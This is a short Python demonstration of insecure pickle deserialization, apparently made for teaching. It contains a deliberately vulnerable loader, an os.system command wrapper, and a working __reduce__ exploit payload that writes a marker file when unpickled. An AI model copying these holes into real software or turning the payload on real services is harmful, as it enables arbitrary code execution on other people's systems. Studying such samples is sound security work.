import pickle
import base64
import os

class UserData:
    def __init__(self, username, role):
        self.username = username
        self.role = role

def deserialize_user_data(serialized_data):
    # DANGEROUS: Insecure Deserialization
    # Unpickling untrusted data can lead to arbitrary code execution
    decoded_data = base64.b64decode(serialized_data)
    user = pickle.loads(decoded_data)
    return user

def execute_system_command(command):
    # DANGEROUS: Arbitrary Command Execution
    # Executing commands constructed from untrusted sources
    os.system(command)

class ExploitPayload:
    # A class designed to execute code when unpickled
    def __reduce__(self):
        return (os.system, ('echo "Hacked!" > /tmp/hacked.txt',))

def generate_exploit():
    payload = ExploitPayload()
    return base64.b64encode(pickle.dumps(payload)).decode('utf-8')

def main():
    print("Normal User:")
    normal_data = base64.b64encode(pickle.dumps(UserData("admin", "admin"))).decode('utf-8')
    user = deserialize_user_data(normal_data)
    print(f"Loaded user: {user.username}, Role: {user.role}")

    print("\nExecuting Exploit Payload:")
    exploit_data = generate_exploit()
    # This will execute the malicious command during deserialization
    deserialize_user_data(exploit_data)
    print("Exploit triggered successfully during deserialization.")

if __name__ == "__main__":
    main()
